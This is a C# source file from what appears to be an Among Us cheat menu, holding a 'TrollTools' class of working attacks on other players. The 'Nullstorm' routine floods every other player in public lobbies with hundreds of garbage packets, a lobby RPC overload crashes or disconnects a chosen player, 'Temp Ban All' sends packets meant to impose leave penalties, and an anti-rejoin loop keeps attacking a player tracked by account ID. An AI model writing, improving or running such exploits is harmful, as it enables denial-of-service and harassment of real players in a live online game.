using System;
using System.Collections.Generic;
using AmongUs.Data;
using AmongUs.InnerNet.GameDataMessages;
using AmongUs.Matchmaking;
using Hazel;
using HydraMenu.network;
using InnerNet;
using UnityEngine;
using HydraTools = HydraMenu.Utilities;

namespace HydralumMobile;

internal static class TrollTools
{
    private const string MissingCosmetic = "missing";

    // Skin Overflow
    private const float OverflowDuration = 30f;
    private const float OverflowWaveInterval = 0.05f;
    private const int SkinRpcsPerWave = 6;

    private static readonly List<string> overflowSkins = new();
    private static bool skinOverflow;
    private static int overflowGameId;
    private static int overflowSkinIndex;
    private static float overflowEnds;
    private static float nextOverflowWave;

    // Nocturne Nullstorm
    private const byte UnicastId = 6;
    private const byte BodyId = 2;
    private const byte GarbageOp = 13;
    private const int PayloadLength = 1000;
    private const int BurstsPerTarget = 7;
    private const int PacketsPerBurst = 50;
    private const uint RussianFilter = 8u;

    private static bool nullstormArmed;
    private static float nextNullstormProbe;
    private static string nullstormReason;

    // Viper-style lobby overload
    private enum RpcKind { Color, Hat, Skin, Visor, Pet, Chat, Level, Anim }

    private static readonly RpcKind[] overloadPool =
    {
        RpcKind.Color, RpcKind.Hat, RpcKind.Skin, RpcKind.Visor,
        RpcKind.Pet, RpcKind.Chat, RpcKind.Level, RpcKind.Anim
    };

    private const int LobbyBursts = 50;
    private const int LobbyRpcsPerBurst = 6;

    private static readonly List<string> overloadHats = new();
    private static readonly List<string> overloadSkins = new();
    private static readonly List<string> overloadVisors = new();
    private static readonly List<string> overloadPets = new();
    private static int overloadSpin;
    private static int overloadPoolOffset;

    // Anti-Rejoin
    private static bool antiRejoin;
    private static WatchedPlayer watched;
    private static float nextAntiRejoinScan;
    private static float nextAntiRejoinKick;

    private sealed class WatchedPlayer
    {
        internal int GameId;
        internal int ClientId;
        internal string Puid = "";
        internal string FriendCode = "";
        internal string LastName = "";
    }

    internal static bool AntiRejoin
    {
        get => antiRejoin;
        set
        {
            antiRejoin = value;
            nextAntiRejoinScan = 0f;
            nextAntiRejoinKick = 0f;
            if (!value) watched = null;
        }
    }

    internal static string SkinOverflowLabel
    {
        get
        {
            if (!skinOverflow) return "Skin Overflow";
            int remaining = Mathf.Max(0, Mathf.CeilToInt(overflowEnds - Time.unscaledTime));
            return $"Skin Overflow — {remaining}s";
        }
    }

    internal static string NullstormLabel => nullstormArmed ? "Nullstorm — Armed" : "Nullstorm";

    internal static string WatchedStatus
    {
        get
        {
            if (watched == null) return "Anti-Rejoin target: disconnect a player first.";

            string identity;
            if (watched.Puid.Length > 0) identity = "PUID";
            else if (watched.FriendCode.Length > 0) identity = "friend code";
            else identity = "client ID fallback; no stable account identity was available";

            return $"Anti-Rejoin target: {watched.LastName} ({identity}).";
        }
    }

    internal static void StartSkinOverflow()
    {
        AmongUsClient client = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;

        if (client == null || !client.AmConnected || me == null || me.Data == null || LobbyBehaviour.Instance == null)
        {
            Say("Join a lobby first.");
            return;
        }

        if (client.AmHost)
        {
            Say("Skin Overflow is intended for someone else's lobby; join as a non-host.");
            return;
        }

        CacheOverflowSkins();
        overflowGameId = client.GameId;
        overflowSkinIndex = 0;
        overflowEnds = Time.unscaledTime + OverflowDuration;
        nextOverflowWave = Time.unscaledTime;
        skinOverflow = true;

        Say($"Skin Overflow started with {overflowSkins.Count} skin IDs for up to 30 seconds.");
    }

    internal static void StopSkinOverflow()
    {
        skinOverflow = false;
        overflowEnds = 0f;
        nextOverflowWave = 0f;
    }

    private static void CacheOverflowSkins()
    {
        overflowSkins.Clear();
        HatManager manager = HatManager.Instance;

        if (manager != null && manager.allSkins != null)
        {
            for (int i = 0; i < manager.allSkins.Length; i++)
            {
                SkinData skin = manager.allSkins[i];
                if (skin == null || string.IsNullOrEmpty(skin.ProductId)) continue;
                overflowSkins.Add(skin.ProductId);
            }
        }

        if (overflowSkins.Count == 0) overflowSkins.Add(MissingCosmetic);
    }

    private static void TickSkinOverflow()
    {
        if (!skinOverflow) return;

        float now = Time.unscaledTime;
        AmongUsClient client = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;

        if (client == null || !client.AmConnected || client.GameId != overflowGameId ||
            me == null || me.Data == null || LobbyBehaviour.Instance == null || now >= overflowEnds)
        {
            StopSkinOverflow();
            return;
        }

        if (now < nextOverflowWave) return;
        nextOverflowWave = now + OverflowWaveInterval;

        NetworkedPlayerInfo.PlayerOutfit outfit = me.CurrentOutfit;
        if (outfit == null)
        {
            StopOverflow();
            return;
        }

        // Network-only handling avoids repeatedly rebuilding our own cosmetics.
        var batch = new BatchedMessage { skipLocalHandling = true };

        for (int i = 0; i < SkinRpcsPerWave; i++)
        {
            string skin = overflowSkins[overflowSkinIndex];
            overflowSkinIndex = (overflowSkinIndex + 1) % overflowSkins.Count;
            batch.QueueSetSkinStr(me, skin, ++outfit.SkinSequenceId);
        }

        batch.FinishBatch();
    }

    private static void StopOverflow()
    {
        skinOverflow = false;
        overflowEnds = 0f;
        nextOverflowWave = 0f;
    }

    internal static void StartNullstorm()
    {
        nullstormArmed = true;
        nextNullstormProbe = 0f;

        InnerNetClient net = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;

        if (net == null || me == null || me.Data == null || net.GameId == 0)
        {
            Say("Nullstorm armed. Join a public lobby; it will fire automatically.");
            return;
        }

        AttemptNullstorm(true);
    }

    internal static void StopNullstorm()
    {
        nullstormArmed = false;
        Say("Nullstorm disarmed.");
    }

    private static void AttemptNullstorm(bool notifyBlocked)
    {
        if (!nullstormArmed) return;

        InnerNetClient net = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;
        if (net == null || me == null || me.Data == null || net.GameId == 0) return;

        string why = NullstormReason;
        if (why != null)
        {
            if (notifyBlocked) Say($"Nullstorm is armed but blocked: {why}.");
            return;
        }

        try
        {
            int hits = 0;
            foreach (PlayerControl player in PlayerControl.AllPlayerControls)
            {
                if (player == null || player.Data == null || player.Data.Disconnected) continue;
                if (player.OwnerId == net.ClientId) continue;

                // Exact Nocturne structure: 7 bursts of 50 = 350 packets per target.
                for (int burst = 0; burst < BurstsPerTarget; burst++)
                    SendNullstormTo(net, player);
                hits++;
            }

            if (hits == 0)
            {
                if (notifyBlocked) Say("Nullstorm is armed and waiting for other players.");
                return;
            }

            nullstormArmed = false;
            Say($"Nullstorm sent 350 packets to each of {hits} player(s).");
        }
        catch (Exception ex)
        {
            nullstormArmed = false;
            Platform.LogError($"Nullstorm: {ex}");
            Say("Nullstorm stopped after a network error. Check the log.");
        }
    }

    private static string NullstormReason
    {
        get
        {
            if (Time.unscaledTime >= nextNullstormProbe) ProbeNullstorm();
            return nullstormReason;
        }
    }

    private static void ProbeNullstorm()
    {
        nextNullstormProbe = Time.unscaledTime + 0.25f;

        if (GameRussian())
        {
            nullstormReason = "Russian game language";
            return;
        }

        if (FilterRussian())
        {
            nullstormReason = "Russian language filter";
            return;
        }

        InnerNetClient net = AmongUsClient.Instance;
        if (LobbyBehaviour.Instance != null && net != null && !net.IsGamePublic)
        {
            nullstormReason = "private lobby";
            return;
        }

        nullstormReason = null;
    }

    private static bool GameRussian()
    {
        if (DataManager.Settings == null || DataManager.Settings.Language == null) return false;
        return DataManager.Settings.Language.CurrentLanguage == SupportedLangs.Russian;
    }

    private static bool FilterRussian()
    {
        if (DataManager.Settings == null || DataManager.Settings.Multiplayer == null) return false;
        return HasRussian(DataManager.Settings.Multiplayer.ClassicFilterSet)
            || HasRussian(DataManager.Settings.Multiplayer.HnSFilterSet);
    }

    private static bool HasRussian(GameFilterSet set)
    {
        if (set == null || set.Filters == null) return false;

        foreach (GameFilter filter in set.Filters)
        {
            if (filter == null || filter.Key != "Language") continue;

            ISubFilter sub = filter.SubFilter;
            if (sub == null) continue;

            LanguageFilter language = sub.TryCast<LanguageFilter>();
            return language != null && (language.AcceptedValues & RussianFilter) != 0;
        }

        return false;
    }

    private static void SendNullstormTo(InnerNetClient net, PlayerControl target)
    {
        int gameId = net.GameId;
        int ownerId = target.OwnerId;
        uint netId = target.NetId;

        for (int i = 0; i < PacketsPerBurst; i++)
        {
            MessageWriter writer = MessageWriter.Get(SendOption.Reliable);
            try
            {
                writer.StartMessage(UnicastId);
                writer.Write(gameId);
                writer.WritePacked(ownerId);
                writer.StartMessage(BodyId);
                writer.WritePacked(netId);
                writer.Write(GarbageOp);
                writer.Write(new string('A', PayloadLength) + i);
                writer.EndMessage();
                writer.EndMessage();
                net.SendOrDisconnect(writer);
            }
            finally
            {
                writer.Recycle();
            }
        }
    }

    internal static void TempBanAll()
    {
        AmongUsClient client = AmongUsClient.Instance;
        if (client == null || !client.AmConnected || PlayerControl.LocalPlayer == null || LobbyBehaviour.Instance == null)
        {
            Say("Join a lobby first.");
            return;
        }

        if (!client.AmHost)
        {
            Say("Temp Ban All only works while you are the host.");
            return;
        }

        bool anyoneElse = false;
        foreach (PlayerControl player in PlayerTools.All())
        {
            if (!PlayerTools.Here(player) || player.AmOwner) continue;
            anyoneElse = true;
            break;
        }

        if (!anyoneElse)
        {
            Say("There are no other players to penalize.");
            return;
        }

        LobbyBehaviour.Instance.Despawn();

        // Supplied Ban480 leave-penalty routine: 98 empty, reliable GameData packets.
        for (int i = 0; i < 98; i++)
        {
            MessageWriter writer = MessageWriter.Get(SendOption.Reliable);
            writer.StartMessage((byte)2);
            writer.Write(client.GameId);
            writer.EndMessage();
            ((InnerNetClient)client).SendOrDisconnect(writer);
            writer.Recycle();
        }

        Say("Temp Ban All sent the leave-penalty packets to the lobby.");
    }

    internal static void DisconnectPlayer(PlayerControl player)
    {
        if (!PlayerTools.Here(player))
        {
            Say("That player has already left.");
            return;
        }

        if (player.AmOwner)
        {
            Say("Choose another player, not yourself.");
            return;
        }

        string name = PlayerTools.Name(player);
        if (!DisconnectNow(player, out string message))
        {
            Say(message);
            return;
        }

        Remember(player, AmongUsClient.Instance.GameId);
        nextAntiRejoinKick = Time.unscaledTime + 1.5f;
        nextAntiRejoinScan = 0f;

        Say($"{message} {name} is now remembered for Anti-Rejoin.");
    }

    private static bool DisconnectNow(PlayerControl player, out string message)
    {
        AmongUsClient client = AmongUsClient.Instance;

        if (client == null || !client.AmConnected || !PlayerTools.Here(player))
        {
            message = "Join a game with that player first.";
            return false;
        }

        if (client.AmHost)
        {
            PlayerTools.Kick(player);
            message = "Host kick sent.";
            return true;
        }

        // Lobby mode: Viper's sender itself does not require ShipStatus or GameStates.Started.
        if (ShipStatus.Instance == null)
        {
            SendLobbyOverload(player);
            message = "Lobby RPC overload sent; the target should disconnect or crash if their client accepts the packets.";
            return true;
        }

        // In-game: retain the already-working Hydra ventilation exploit.
        if (PlayerTools.IsHost(player))
        {
            message = "The in-game ventilation exploit cannot disconnect the lobby host.";
            return false;
        }

        if (!HydraTools.IsAnticheatPresent())
        {
            message = "The in-game ventilation exploit only works in server-authoritative lobbies.";
            return false;
        }

        PlayerTools.Kick(player);
        message = "Ventilation disconnect sent.";
        return true;
    }

    private static void CacheOverloadCosmetics()
    {
        overloadHats.Clear();
        overloadSkins.Clear();
        overloadVisors.Clear();
        overloadPets.Clear();

        HatManager manager = HatManager.Instance;
        if (manager == null) return;

        if (manager.allHats != null)
        {
            for (int i = 0; i < manager.allHats.Length; i++)
            {
                HatData item = manager.allHats[i];
                if (item != null && !string.IsNullOrEmpty(item.ProductId)) overloadHats.Add(item.ProductId);
            }
        }

        if (manager.allSkins != null)
        {
            for (int i = 0; i < manager.allSkins.Length; i++)
            {
                SkinData item = manager.allSkins[i];
                if (item != null && !string.IsNullOrEmpty(item.ProductId)) overloadSkins.Add(item.ProductId);
            }
        }

        if (manager.allVisors != null)
        {
            for (int i = 0; i < manager.allVisors.Length; i++)
            {
                VisorData item = manager.allVisors[i];
                if (item != null && !string.IsNullOrEmpty(item.ProductId)) overloadVisors.Add(item.ProductId);
            }
        }

        if (manager.allPets != null)
        {
            for (int i = 0; i < manager.allPets.Length; i++)
            {
                PetData item = manager.allPets[i];
                if (item != null && !string.IsNullOrEmpty(item.ProductId)) overloadPets.Add(item.ProductId);
            }
        }
    }

    private static void SendLobbyOverload(PlayerControl target)
    {
        CacheOverloadCosmetics();

        // One press sends 50 Viper-style six-RPC packets directly to this player.
        for (int burst = 0; burst < LobbyBursts; burst++)
        {
            MessageWriter writer = MessageWriter.Get(SendOption.Reliable);
            try
            {
                // GameDataTo -> selected player's OwnerId only.
                writer.StartMessage((byte)InnerNet.Tags.GameDataTo);
                writer.Write(AmongUsClient.Instance.GameId);
                writer.WritePacked(target.OwnerId);

                for (int i = 0; i < LobbyRpcsPerBurst; i++)
                {
                    RpcKind kind = overloadPool[(overloadPoolOffset + i) % overloadPool.Length];
                    writer.StartMessage((byte)GameDataTypes.RpcFlag);
                    writer.WritePacked(target.NetId);
                    WriteLobbyRpc(kind, writer);
                    writer.EndMessage();
                }

                writer.EndMessage();
                AmongUsClient.Instance.SendOrDisconnect(writer);
            }
            finally
            {
                writer.Recycle();
            }

            overloadPoolOffset = (overloadPoolOffset + 1) % overloadPool.Length;
        }
    }

    private static void WriteLobbyRpc(RpcKind kind, MessageWriter writer)
    {
        switch (kind)
        {
            case RpcKind.Color:
                writer.Write((byte)RpcCalls.SetColor);
                writer.Write((byte)(++overloadSpin % Palette.PlayerColors.Length));
                break;

            case RpcKind.Hat:
                WriteLobbyCosmetic(writer, RpcCalls.SetHatStr, PickOverloadCosmetic(overloadHats));
                break;

            case RpcKind.Skin:
                WriteLobbyCosmetic(writer, RpcCalls.SetSkinStr, PickOverloadCosmetic(overloadSkins));
                break;

            case RpcKind.Visor:
                WriteLobbyCosmetic(writer, RpcCalls.SetVisorStr, PickOverloadCosmetic(overloadVisors));
                break;

            case RpcKind.Pet:
                WriteLobbyCosmetic(writer, RpcCalls.SetPetStr, PickOverloadCosmetic(overloadPets));
                break;

            case RpcKind.Chat:
                writer.Write((byte)RpcCalls.SendChat);
                writer.Write(new string('W', 240));
                break;

            case RpcKind.Level:
                writer.Write((byte)RpcCalls.SetLevel);
                writer.Write((uint)(++overloadSpin * 7));
                break;

            case RpcKind.Anim:
                writer.Write((byte)RpcCalls.PlayAnimation);
                writer.Write((byte)0);
                break;
        }
    }

    private static void WriteLobbyCosmetic(MessageWriter writer, RpcCalls call, string productId)
    {
        writer.Write((byte)call);
        writer.Write(productId);
    }

    private static string PickOverloadCosmetic(List<string> source)
    {
        if (source.Count == 0) return MissingCosmetic;
        return source[++overloadSpin % source.Count];
    }

    private static void Remember(PlayerControl player, int gameId)
    {
        watched = new WatchedPlayer
        {
            GameId = gameId,
            ClientId = player.Data.ClientId,
            Puid = player.Data.Puid ?? "",
            FriendCode = player.Data.FriendCode ?? "",
            LastName = PlayerTools.Name(player)
        };
    }

    private static bool IsWatched(PlayerControl player)
    {
        if (watched == null || player == null || player.Data == null) return false;

        if (watched.Puid.Length > 0)
        {
            string puid = player.Data.Puid ?? "";
            return puid.Length > 0 && string.Equals(watched.Puid, puid, StringComparison.Ordinal);
        }

        if (watched.FriendCode.Length > 0)
        {
            string friendCode = player.Data.FriendCode ?? "";
            return friendCode.Length > 0 &&
                string.Equals(watched.FriendCode, friendCode, StringComparison.OrdinalIgnoreCase);
        }

        // This fallback cannot be guaranteed across a completely new connection.
        return player.Data.ClientId == watched.ClientId;
    }

    private static void TickAntiRejoin()
    {
        if (!antiRejoin || watched == null) return;

        float now = Time.unscaledTime;
        if (now < nextAntiRejoinScan) return;
        nextAntiRejoinScan = now + 0.25f;

        AmongUsClient client = AmongUsClient.Instance;
        if (client == null || !client.AmConnected || PlayerControl.LocalPlayer == null) return;

        if (client.GameId != watched.GameId)
        {
            watched = null;
            return;
        }

        if (now < nextAntiRejoinKick) return;

        foreach (PlayerControl player in PlayerTools.All())
        {
            if (!PlayerTools.Here(player) || player.AmOwner || !IsWatched(player)) continue;

            if (DisconnectNow(player, out _))
            {
                watched.ClientId = player.Data.ClientId;
                watched.LastName = PlayerTools.Name(player);
                nextAntiRejoinKick = now + 1.5f;
            }

            break;
        }
    }

    internal static void Tick()
    {
        TickSkinOverflow();
        AttemptNullstorm(false);
        TickAntiRejoin();
    }

    private static void Say(string message) => MenuPlugin.Window.Say(message);
}
